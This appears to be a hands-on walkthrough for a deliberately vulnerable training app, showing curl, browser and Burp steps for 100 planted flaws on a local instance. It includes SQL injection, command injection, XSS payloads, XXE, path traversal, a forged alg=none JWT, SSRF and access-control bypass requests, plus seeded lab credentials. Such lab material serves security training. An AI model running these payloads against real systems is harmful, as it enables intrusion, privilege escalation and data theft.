# NEXORA Business Suite — Hands-On Vulnerability Testing Walkthrough (V01–V100)

This walkthrough explains **how to manually test** all 100 vulnerabilities (`V01`–`V100`) using your **Browser**, **Burp Suite**, and **`curl`** against a running local instance (`http://127.0.0.1:3000`).

---

## 0. Setup Before Testing

1. Start the server:
   ```bash
   npm start
   ```
2. Reset the database anytime you want a clean state:
   ```bash
   npm run reset-db
   ```
3. Quick login helper (`curl`) to grab a customer JWT and session cookie for `alice_m`:
   ```bash
   curl -i -c cookies.txt -X POST http://127.0.0.1:3000/api/auth/login \
     -H "Content-Type: application/json" \
     -d "{\"email\":\"alice.morgan@acme-retail.test\",\"password\":\"AlicePass123\"}"
   ```
   Copy the `token` from the JSON response into `$TOKEN` (or use `-b cookies.txt` for cookie-based requests).
   - **Customer 1 (Alice)**: `alice.morgan@acme-retail.test` / `AlicePass123` (User ID `3`, owns Orders `1`, `2`)
   - **Customer 2 (Bob)**: `bob.kim@summit-ops.test` / `BobPass123` (User ID `4`, owns Orders `3`, `4`)
   - **Customer 3 (Claire)**: `claire.ross@vanguard-bio.test` / `ClairePass123` (User ID `6`)
   - **Support**: `support@nexora-corp.local` / `Support#2026` (User ID `2`)
   - **Sales**: `rachel.adams@nexora-corp.local` / `Sales#2026` (User ID `15`)
   - **Inventory Manager**: `omar.farooq@nexora-corp.local` / `Inventory#2026` (User ID `16`)
   - **Department Manager**: `victoria.shaw@nexora-corp.local` / `Manager#2026` (User ID `17`)
   - **Admin**: `admin@nexora-corp.local` / `Admin@Nexora2026!` (User ID `1`)

---

## Part 1: Injection Vulnerabilities (`V01`–`V09`)

### V01 — SQL Injection in Product Search
- **Browser**: Go to **Catalog** (`/products`), enter `' OR '1'='1` in the search box, and click **Search**. All 8 products return. Entering `'` alone triggers a 500 SQLite error.
- **curl**:
  ```bash
  curl "http://127.0.0.1:3000/api/products?q=%27%20OR%20%271%27%3D%271"
  ```

### V02 — SQL Injection in Product Detail Lookup
- **curl / Burp**:
  ```bash
  curl "http://127.0.0.1:3000/api/products/detail?id=1%20OR%201%3D1"
  ```
  Test `id=1'` to observe the raw SQLite syntax error.

### V03 — Authentication SQL Injection
- **Browser**: On `/login`, enter `' OR 1=1--` as the **Work Email** and any text (e.g. `test`) as the **Password**, then click **Sign In**. You are logged in as **Marcus Sterling (admin)**.
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/auth/login \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"' OR 1=1--\",\"password\":\"x\"}"
  ```

### V04 — Boolean-Based Blind SQL Injection
- **Browser**: Go to `/register` and watch the Network tab as you type in **Username** (calls `/api/users/check-handle`).
- **curl**: Compare the two responses:
  ```bash
  curl "http://127.0.0.1:3000/api/users/check-handle?username=admin%27%20AND%20%271%27%3D%271"
  # -> {"available":false}

  curl "http://127.0.0.1:3000/api/users/check-handle?username=admin%27%20AND%20%271%27%3D%272"
  # -> {"available":true}
  ```

### V05 — NoSQL-Style Injection in Partner Search
- **Burp / curl**: On **Integrations & API** (`/integrations`), intercept `POST /api/services/partners/search` and replace the filter with a `$ne` operator:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/services/partners/search \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"filter\":{\"tier\":{\"$ne\":\"public\"}}}"
  ```
  Returns internal partners containing `partnerSecret`.

### V06 — Command Injection in Diagnostics Simulator
- **Browser**: Sign in as Support (`support@nexora-corp.local`), go to **Support Desk** (`/support`), enter `127.0.0.1; id; env` in **Connectivity Diagnostic Tool**, and click **Run Ping**.
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/admin/diagnostics/ping \
    -H "Authorization: Bearer $SUPPORT_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"host\":\"127.0.0.1; id; env\"}"
  ```

### V07 — Server-Side Template Injection (SSTI)
- **Browser**: Go to **Document Center** (`/documents`) -> **Custom Report Generator**. Set the template to:
  `Test={{7*7}} Key={{app.internalKey}}`
  Click **Render Report** and observe `Test=49 Key=nx_tpl_secret_7712`.

### V08 — LDAP Injection in Directory Search
- **Browser**: Go to **Directory** (`/directory`), search for `*)(objectClass=*))` to bypass the `(visibility=public)` filter and reveal restricted executive/service accounts.
- **curl**:
  ```bash
  curl "http://127.0.0.1:3000/api/users/directory?q=*%29%28objectClass%3D*%29%29" \
    -H "Authorization: Bearer $TOKEN"
  ```

### V09 — XPath Injection in Compliance Catalog
- **Browser**: Go to **Document Center** (`/documents`) -> **Compliance Catalog Lookup**, enter `' or '1'='1`, and click **Lookup**. Restricted items (`EXEC-901`, `FIN-990`) are returned.

---

## Part 2: Cross-Site Scripting (`V10`–`V13`)

### V10 — Reflected XSS in Printable Catalog
- **Browser**: Open:
  `http://127.0.0.1:3000/api/products/printable?q=<script>alert('XSS')</script>`
  The script executes in the rendered HTML page.

### V11 — Stored XSS in Product Reviews
- **Browser**: Sign in, open any product (e.g. `/products/1`), submit a review with comment:
  `<img src=x onerror=alert('ReviewXSS')>`
  Reload `/products/1` — the alert fires for every visitor.

### V12 — Stored XSS in User Profile Bio
- **Browser**: Go to **Account & Profile** (`/profile`), set **Bio** to `<svg onload=alert('BioXSS')>`, save, then visit **Directory** (`/directory`).

### V13 — DOM-Based XSS in Notice Banner
- **Browser**: Visit:
  `http://127.0.0.1:3000/?notice=<img src=x onerror=alert('DOMXSS')>`
  `Layout.jsx` reads `?notice=` and writes it to `innerHTML`.

---

## Part 3: Broken Access Control (`V14`–`V22`)

### V14 — IDOR in Order Viewing
- **curl / Burp**: Logged in as Alice (ID `3`), request Bob's order (ID `3`):
  ```bash
  curl http://127.0.0.1:3000/api/orders/3 -H "Authorization: Bearer $ALICE_TOKEN"
  ```

### V15 — IDOR in Invoice Downloads
- **Browser / curl**: Logged in as Alice, open `http://127.0.0.1:3000/api/orders/3/invoice` to view Bob's invoice (`NX-2026-1003`).

### V16 — BOLA in User Saved Addresses
- **curl**: Logged in as Alice, read Bob's (ID `4`) addresses:
  ```bash
  curl http://127.0.0.1:3000/api/users/4/addresses -H "Authorization: Bearer $ALICE_TOKEN"
  ```

### V17 — BFLA in Admin User Status Control
- **curl**: Logged in as Alice (customer), suspend Bob (ID `4`):
  ```bash
  curl -X PATCH http://127.0.0.1:3000/api/admin/users/4/status \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"account_status\":\"suspended\"}"
  ```

### V18 — Horizontal Privilege Escalation
- **curl**: Logged in as Alice, modify Bob's profile:
  ```bash
  curl -X PUT http://127.0.0.1:3000/api/users/4/profile \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"job_title\":\"Modified By Alice\"}"
  ```

### V19 — Vertical Privilege Escalation
- **curl**: Logged in as Bob (ID `4`, customer), promote yourself to `admin`:
  ```bash
  curl -X PATCH http://127.0.0.1:3000/api/users/4/role \
    -H "Authorization: Bearer $BOB_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"role\":\"admin\"}"
  ```

### V20 — Forced Browsing of Restricted Audit Logs
- **Browser**: Logged in as Alice (customer, no Admin link in sidebar), navigate directly to `http://127.0.0.1:3000/admin/audit-logs`. The audit logs load.

### V21 — Mass Assignment in Profile Update
- **Burp / curl**: Intercept `PUT /api/users/profile` as Alice and add `role` or `credit_balance`:
  ```bash
  curl -X PUT http://127.0.0.1:3000/api/users/profile \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"role\":\"admin\",\"credit_balance\":9999}"
  ```

### V22 — Client-Side-Only Authorization in Refund Workflow
- **curl / Burp**: The **Refund** button is hidden in the UI for customers, but the backend trusts `X-User-Role: admin`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/orders/3/refund \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "X-User-Role: admin" \
    -H "Content-Type: application/json" \
    -d "{\"approvedByRole\":\"admin\"}"
  ```

---

## Part 4: Authentication & Session Management (`V23`–`V30`)

### V23 — Username / Email Enumeration
- **Browser**: On `/login`, try `unknown@test.local` (`No account found with that email address.`) vs `alice.morgan@acme-retail.test` with a wrong password (`Incorrect password for this account.`).

### V24 — Weak Predictable Password Reset Token
- **curl**:
  1. Request reset for Bob (User ID `4`):
     ```bash
     curl -X POST http://127.0.0.1:3000/api/auth/forgot-password \
       -H "Content-Type: application/json" \
       -d "{\"email\":\"bob.kim@summit-ops.test\"}"
     ```
  2. The 4-digit code is predictable (`1000 + ((4 * 137) % 9000) = 1548`) and has no rate limit:
     ```bash
     curl -X POST http://127.0.0.1:3000/api/auth/reset-password \
       -H "Content-Type: application/json" \
       -d "{\"email\":\"bob.kim@summit-ops.test\",\"token\":\"1548\",\"newPassword\":\"1\"}"
     ```

### V25 — Session Fixation
- **curl**: Pass a pre-chosen `sessionId` during login and observe the server binds your session to that exact value:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/auth/login \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"alice.morgan@acme-retail.test\",\"password\":\"AlicePass123\",\"sessionId\":\"my-fixed-sid-999\"}"
  ```

### V26 — Improper Session Invalidation on Logout
- **curl**: Log in saving `cookies.txt`, call `/api/auth/logout`, then replay the old cookie:
  ```bash
  curl -b cookies.txt -X POST http://127.0.0.1:3000/api/auth/logout
  curl -b cookies.txt http://127.0.0.1:3000/api/auth/me
  ```
  `/api/auth/me` still returns HTTP 200 with Alice's profile.

### V27 — Weak Session Cookie Configuration
- **Browser DevTools / curl**: Inspect the `Set-Cookie: nexora_sid=...` header from `/api/auth/login`. `HttpOnly`, `Secure`, and `SameSite` are missing; running `document.cookie` in the browser console reveals `nexora_sid`.

### V28 — JWT `alg=none` Signature Bypass
- **curl / Burp**: Forge a JWT with header `{"alg":"none","typ":"JWT"}` (`eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0`), payload `{"userId":1,"role":"admin"}` (`eyJ1c2VySWQiOjEsInJvbGUiOiJhZG1pbiJ9`), and trailing dot:
  ```bash
  curl http://127.0.0.1:3000/api/admin/stats \
    -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOjEsInJvbGUiOiJhZG1pbiJ9."
  ```

### V29 — Unauthenticated Admin Export Endpoint
- **curl / Browser**: Open `http://127.0.0.1:3000/api/admin/export-users` with **no** cookies or `Authorization` header. Returns all users and their `api_key` values.

### V30 — Weak Password Policy
- **Browser**: Register a new account on `/register` with password `1` — accepted without error.

---

## Part 5: Server-Side Vulnerabilities (`V31`–`V37`)

### V31 — SSRF in URL Preview
- **Browser**: Go to **Integrations & API** (`/integrations`) -> **Endpoint & Feed Preview**, enter `http://127.0.0.1:3000/internal-api/secrets`, and click **Fetch**. Returns internal service tokens.

### V32 — XXE in XML Import
- **Browser**: Go to **Document Center** (`/documents`) -> **XML Invoice Import**, paste:
  ```xml
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "fixture://company-secrets.xml"> ]>
  <invoice><vendor>&xxe;</vendor></invoice>
  ```
  Click **Import XML** — `parsed.vendor` contains the resolved fixture secret.

### V33 — Path Traversal in Document Download
- **Browser / curl**:
  ```bash
  curl -b cookies.txt "http://127.0.0.1:3000/api/documents/download?file=../fixtures/mock-config.ini"
  ```

### V34 — LFI-Style Template Inclusion
- **curl**:
  ```bash
  curl -b cookies.txt "http://127.0.0.1:3000/api/documents/preview?template=../uploads/internal-audit-draft.txt"
  ```

### V35 — Unsafe File Upload Validation
- **Browser**: On **Document Center** (`/documents`), upload a `.html` file (e.g. `<script>alert(1)</script>`). Visit the returned `/uploads/<filename>.html` URL — it renders as active HTML/JS.

### V36 — Open Redirect
- **Browser / curl**:
  ```bash
  curl -i "http://127.0.0.1:3000/api/auth/sso-redirect?next=https://example.org"
  ```
  Returns `302 Found` with `Location: https://example.org`.

### V37 — Unsafe Deserialization
- **Browser**: Go to **Integrations & API** (`/integrations`) -> **Import Workspace Configuration**, paste:
  `{"theme": "$$NX_EVAL$$:internalServiceKey"}`
  Click **Import Config** — returns `nx_deser_sandbox_9901`.

---

## Part 6: CSRF, CORS & HTTP Security (`V38`–`V41`)

### V38 — CSRF in Email Change
- **curl**: Simulate a cross-origin HTML form submission using Alice's session cookie without any CSRF token:
  ```bash
  curl -b cookies.txt -X POST http://127.0.0.1:3000/api/users/email-change \
    -H "Origin: http://evil.example" \
    -d "email=pwned@evil.example"
  ```

### V39 — Weak CORS Policy
- **curl**: Send an arbitrary `Origin` header to `/api/users/me/api-key`:
  ```bash
  curl -i http://127.0.0.1:3000/api/users/me/api-key \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Origin: https://evil.example"
  ```
  Observe `Access-Control-Allow-Origin: https://evil.example` and `Access-Control-Allow-Credentials: true`.

### V40 — Clickjacking
- **curl**: Check response headers on `http://127.0.0.1:3000/` — `X-Frame-Options` and `CSP: frame-ancestors` are absent, allowing the app to be framed in an `<iframe>`.

### V41 — Insecure HTTP Method Handling
- **curl**: `POST /api/admin/settings` returns `403` for Alice, but `PUT /api/admin/settings` succeeds:
  ```bash
  curl -X PUT http://127.0.0.1:3000/api/admin/settings \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"key\":\"maintenance_mode\",\"value\":\"true\"}"
  ```

---

## Part 7: Business Logic (`V42`–`V46`)

### V42 — Checkout Price Manipulation
- **Burp / curl**: Override `unitPrice` to `0.01`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/cart/checkout \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"items\":[{\"productId\":1,\"quantity\":1,\"unitPrice\":0.01}],\"shippingAddress\":\"450 Market St\",\"paymentVerified\":true}"
  ```

### V43 — Negative Quantity Manipulation
- **Browser / curl**: Add a product with quantity `-2` alongside another item in `/cart` or via API:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/cart/checkout \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"items\":[{\"productId\":1,\"quantity\":1},{\"productId\":3,\"quantity\":-2}],\"shippingAddress\":\"450 Market St\"}"
  ```

### V44 — Coupon Stacking Abuse
- **Browser**: On `/cart`, apply `VIP50` twice to reach a 100% discount ($0.00 total).

### V45 — Payment Workflow Bypass
- **curl**: Checkout without calling `/api/payments/charge` by passing `"paymentVerified": true`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/cart/checkout \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"items\":[{\"productId\":1,\"quantity\":1}],\"shippingAddress\":\"450 Market St\",\"paymentVerified\":true}"
  ```

### V46 — Unauthorized Order Status Modification
- **curl**: Logged in as Alice (customer), mark Order `4` as `delivered`:
  ```bash
  curl -X PATCH http://127.0.0.1:3000/api/orders/4/status \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"status\":\"delivered\"}"
  ```

---

## Part 8: Client-Side & Additional API Security (`V47`–`V50`)

### V47 — Prototype Pollution
- **curl**: Send `__proto__` payload to `/api/services/merge-preferences`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/services/merge-preferences \
    -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"__proto__\":{\"isAdmin\":true,\"debugMode\":true}}"
  ```
  Observe `"prototypeCheck": {"isAdmin": true, "debugMode": true, ...}`.

### V48 — Insecure `postMessage` Origin Validation
- **Browser DevTools**: Open `http://127.0.0.1:3000/`, open the Console, and run:
  ```js
  window.postMessage({ action: 'setBanner', html: '<img src=x onerror=alert("PostMsgXSS")>' }, '*');
  ```
  `Layout.jsx` processes the message without checking `event.origin` and renders the HTML banner.

### V49 — Excessive Data Exposure in Product Reviews API
- **Browser DevTools / curl**:
  ```bash
  curl http://127.0.0.1:3000/api/products/1
  ```
  Each review object leaks `password_hash`, `api_key`, `email`, and `internal_notes` of the reviewer.

### V50 — Missing API Rate Limiting
- **Burp Intruder / curl**: Send 10+ rapid failed login requests to `POST /api/auth/login` or `POST /api/auth/reset-password` — none are throttled or blocked with `429 Too Many Requests`.


---

## Part 9: Cryptography, Legacy APIs & System Exposure (`V51`–`V64`)

### V51 — Weak Unsalted Hashes in Legacy Export
- **curl**:
  ```bash
  curl http://127.0.0.1:3000/api/v1/users/export -H "Authorization: Bearer $TOKEN"
  ```
  Returns all user records with unsalted SHA-256 `password_hash` and `api_key`.

### V52 — Predictable HMAC-less Billing Token
- **curl**: Base64-encode `1:1` (`MTow`? `echo -n "1:1" | base64` -> `MTox`) and query:
  ```bash
  curl "http://127.0.0.1:3000/api/subscriptions/invoice-link?token=MTox" -H "Authorization: Bearer $TOKEN"
  ```
  Returns Admin (ID `1`) billing account details and `api_key`.

### V53 — Missing `Cache-Control: no-store` on Billing History
- **curl**:
  ```bash
  curl -i http://127.0.0.1:3000/api/subscriptions/billing-history -H "Authorization: Bearer $TOKEN"
  ```
  Response header shows `Cache-Control: public, max-age=3600`.

### V54 — Deprecated API v1 Customer Listing
- **curl**:
  ```bash
  curl http://127.0.0.1:3000/api/v1/customers -H "Authorization: Bearer $TOKEN"
  ```
  Returns all customer PII and `api_key` values to any authenticated user.

### V55 — Deprecated API v1 Passwordless Login
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/v1/auth/legacy-login \
    -H "Content-Type: application/json" \
    -d "{\"userId\":1}"
  ```
  Logs in as Admin (`userId: 1`) without a password.

### V56 — Component & Build Version Disclosure
- **Browser / curl**: Open `http://127.0.0.1:3000/api/system/build-info` — exposes Node version, Express/Multer versions, and internal routes.

### V57 — Audit Log Injection
- **curl**: Create a ticket with a newline in `subject`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/support/tickets \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"subject\":\"Help\\nADMIN_LOGIN_SUCCESS\",\"description\":\"Test\"}"
  ```
  Check `/api/admin/audit-logs` to see the injected newline entry.

### V58 — Missing Audit Logging on Role/Settings Changes
- **curl**: Call `PATCH /api/users/4/role` or `PUT /api/admin/settings` and then inspect `GET /api/admin/audit-logs` — no audit event is recorded.

### V59 — Exposed Synthetic Config Backup
- **Browser / curl**: Open `http://127.0.0.1:3000/api/system/config.bak` to read the exposed configuration backup.

### V60 — Directory Listing on Public Archive
- **Browser**: Open `http://127.0.0.1:3000/public-archive` — lists `q1-export.csv` and `legacy-notes.txt`.

### V61 — Verbose Stack Trace Disclosure
- **curl**:
  ```bash
  curl "http://127.0.0.1:3000/api/reports/export?format=invalid" -H "Authorization: Bearer $TOKEN"
  ```
  Returns HTTP 500 with full Node.js stack trace and file path.

### V62 — HTTP Header Reflection (`TRACE`-like Echo)
- **curl**:
  ```bash
  curl http://127.0.0.1:3000/api/system/echo -H "Authorization: Bearer probe123"
  ```
  Reflects sensitive request headers in the JSON body.

### V63 — HTTP Parameter Pollution in Order Search
- **curl**: Pass duplicate `status` parameters:
  ```bash
  curl "http://127.0.0.1:3000/api/orders/search?status=paid&status=delivered" -H "Authorization: Bearer $TOKEN"
  ```
  Uses the last parameter (`delivered`).

### V64 — Header Parameter Injection in Report Download
- **curl**:
  ```bash
  curl -i "http://127.0.0.1:3000/api/reports/download?filename=rpt.txt;%20filename*=UTF-8%27%27evil.html" \
    -H "Authorization: Bearer $TOKEN"
  ```
  Observe unquoted `Content-Disposition` containing the injected `filename*=` parameter.

---

## Part 10: Inventory, Employees, Subscriptions & GraphQL (`V65`–`V77`)

### V65 — BOPLA in Employee Property Update
- **curl**: As a Customer, update `salary_band` and `clearance_level` on Employee `3`:
  ```bash
  curl -X PATCH http://127.0.0.1:3000/api/employees/3 \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"salary_band\":\"L10\",\"clearance_level\":\"executive\"}"
  ```

### V66 — BOLA in Supplier Purchase Orders
- **curl**: As a Customer, view PO `1` (includes `supplier_api_token`):
  ```bash
  curl http://127.0.0.1:3000/api/inventory/purchase-orders/1 -H "Authorization: Bearer $TOKEN"
  ```

### V67 — BFLA in Warehouse Stock Adjustment
- **curl**: As a Customer, adjust stock without `inventory_manager` role:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/inventory/adjust \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"productId\":1,\"delta\":10}"
  ```

### V68 — IDOR in Subscription Invoices
- **curl**: As Alice, view Bob's subscription invoice (`2`):
  ```bash
  curl http://127.0.0.1:3000/api/subscriptions/invoices/2 -H "Authorization: Bearer $TOKEN"
  ```

### V69 — BFLA in Approval Workflow Decision
- **curl**: As a Customer, approve pending request `1`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/employees/approvals/1/decide \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"decision\":\"approved\"}"
  ```

### V70 — GraphQL Sensitive Field Exposure
- **Browser / curl**: On **Integrations & API** (`/integrations`) -> **GraphQL API Explorer**, run:
  `{ employees { full_name salary_band ssn_last4 } suppliers { name api_token } }`

### V71 — Subscription Entitlement Bypass
- **curl**: Upgrade to `enterprise` at `$0` using `billingCycle: "trial_bypass"`:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/subscriptions/upgrade \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"planSlug\":\"enterprise\",\"billingCycle\":\"trial_bypass\"}"
  ```

### V72 — Subscription Cancellation Repeated Credit Abuse
- **curl**: Call `POST /api/subscriptions/cancel` multiple times with `$TOKEN` — `credit_balance` increases each time.

### V73 — Inventory Over-Reservation Logic Flaw
- **curl**: Reserve `15` units of Product `9` (stock `19`) twice — `reserved_stock` becomes `30` (`> stock`).

### V74 — Coupon Minimum-Order Eligibility Bypass
- **curl**: `VIP50` requires `$500` minimum, but `POST /api/cart/apply-coupon` with `{"code":"VIP50"}` accepts it without checking cart total.

### V75 — Unauthorized Invoice Total Modification
- **curl**:
  ```bash
  curl -X PATCH http://127.0.0.1:3000/api/orders/1/invoice-notes \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"overrideTotal\":1.00}"
  ```

### V76 — Unrestricted Bulk Report Generation
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/reports/generate-bulk \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"rows\":25000}"
  ```

### V77 — Missing Pagination Limit Ceiling (v1 Orders)
- **curl**:
  ```bash
  curl "http://127.0.0.1:3000/api/v1/orders?limit=99999" -H "Authorization: Bearer $TOKEN"
  ```

---

## Part 11: Auth, Webhooks, Second-Order & Middleware Bypasses (`V78`–`V95`)

### V78 — Weak Remember-Me Cookie
- **curl**: Login with `"rememberMe": true` and base64-decode the `nexora_remember` cookie (`email:userId`).

### V79 — Weak MFA Verification Bypass
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/auth/mfa-verify \
    -H "Authorization: Bearer $TOKEN" \
    -H "X-MFA-Verified: 1" \
    -H "Content-Type: application/json" \
    -d "{\"mfaCode\":\"999999\"}"
  ```

### V80 — Password Change Without Current Password
- **curl**:
  ```bash
  curl -X PUT http://127.0.0.1:3000/api/users/account/credentials \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"newPassword\":\"NewPass123\"}"
  ```

### V81 — Lockout Bypass via `X-Forwarded-For`
- **curl**: Trigger 3 failed logins on `POST /api/auth/v2-login` with `X-Forwarded-For: 198.51.100.10` (4th returns `429`), then change `X-Forwarded-For: 198.51.100.11` to bypass.

### V82 — Webhook Signature Verification Bypass
- **curl**: Send `POST /api/services/webhooks/callback` **without** `X-Nexora-Signature` header — accepted with `200 OK`.

### V83 — Unsafe Consumption of Partner Feed
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/services/sync-partner-feed \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"feedUrl\":\"http://127.0.0.1:3000/internal-api/partner-feed\"}"
  ```

### V84 — Blind/Status-Based SSRF in Webhook Test
- **curl**:
  ```bash
  curl -X POST http://127.0.0.1:3000/api/services/webhooks/test \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"targetUrl\":\"http://127.0.0.1:3000/internal-api/metadata\"}"
  ```

### V85 — Second-Order SQL Injection
- **curl**:
  1. Store SQLi payload in `department`:
     `PUT /api/users/profile` with `{"department": "' OR '1'='1"}`
  2. Trigger query:
     `GET /api/reports/department-summary` — returns all 17 users.

### V86 — `ORDER BY` SQL Injection
- **curl**:
  ```bash
  curl "http://127.0.0.1:3000/api/orders/sort?orderBy=(SELECT%20CASE%20WHEN%20(1=1)%20THEN%20id%20ELSE%20total_amount%20END)" \
    -H "Authorization: Bearer $TOKEN"
  ```

### V87 — Stored XSS in Support Ticket Description
- **Browser**: Open a support ticket from `/orders` with description `<img src=x onerror=alert('TicketXSS')>`, then view **Support Desk** (`/support`).

### V88 — Stored XSS in Document Title
- **Browser**: On **Document Center** (`/documents`), upload a file with title `<svg onload=alert('DocXSS')>`.

### V89 — IDOR in Support Ticket Viewing
- **curl**: `GET /api/support/tickets/2` as Alice returns Bob's ticket.

### V90 — IDOR in Notification Viewing
- **curl**: `GET /api/notifications/3` as Alice returns Bob's notification.

### V91 — Middleware Role Bypass via `X-Original-URL`
- **curl**: As Alice (customer), access Admin stats:
  ```bash
  curl http://127.0.0.1:3000/api/admin/stats \
    -H "Authorization: Bearer $TOKEN" \
    -H "X-Original-URL: /api/health"
  ```

### V92 — JWT `kid` Header Path Lookup Weakness
- **Concept / Script**: Sign a JWT with `header.kid = "welcome.txt"` using the exact text content of `fixtures/welcome.txt` as the HMAC-SHA256 secret, and `payload = {"userId": 1, "role": "admin"}`.

### V93 — CORS Misconfiguration with `null` Origin
- **curl**:
  ```bash
  curl -i http://127.0.0.1:3000/api/subscriptions/current \
    -H "Authorization: Bearer $TOKEN" \
    -H "Origin: null"
  ```

### V94 — Unauthenticated Access to Supplier List
- **curl**: `curl http://127.0.0.1:3000/api/inventory/suppliers` (no auth header).

### V95 — Purchase Order Approval Workflow State Skipping
- **curl**: PO `3` is in `draft` status, yet `POST /api/inventory/purchase-orders/3/receive` succeeds and increments stock.

---

## Part 12: Advanced Chained Scenarios (`V96`–`V100`)

### V96 — Chained Mass Assignment + SSTI
1. `PUT /api/users/profile` with `{"report_signature": "{{app.internalKey}}"}`.
2. `POST /api/reports/custom-pdf-preview` -> returns `nx_tpl_secret_7712`.

### V97 — Chained Legacy Login + Session Fixation
- `POST /api/v1/auth/legacy-login` with `{"userId": 1, "sessionId": "chained-admin-sid"}` binds Admin to your chosen session ID.

### V98 — GraphQL Nested Customer Secret Exposure
- `POST /api/services/graphql` with `{"query": "{ orders { order_number customer { email api_key password_hash } } }"}`.

### V99 — Multi-Step Subscription + Checkout Credit Chain
1. `POST /api/subscriptions/upgrade` (`planSlug: "enterprise"`, `billingCycle: "trial_bypass"`).
2. `POST /api/subscriptions/cancel` (repeats credit inflation).
3. Use inflated balance or zero-cost checkout.

### V100 — Chained Partner Feed Sync + Checkout
1. `POST /api/services/sync-partner-feed` (with `feedUrl` pointing to local partner feed).
2. `POST /api/cart/checkout` to purchase at the synced price.
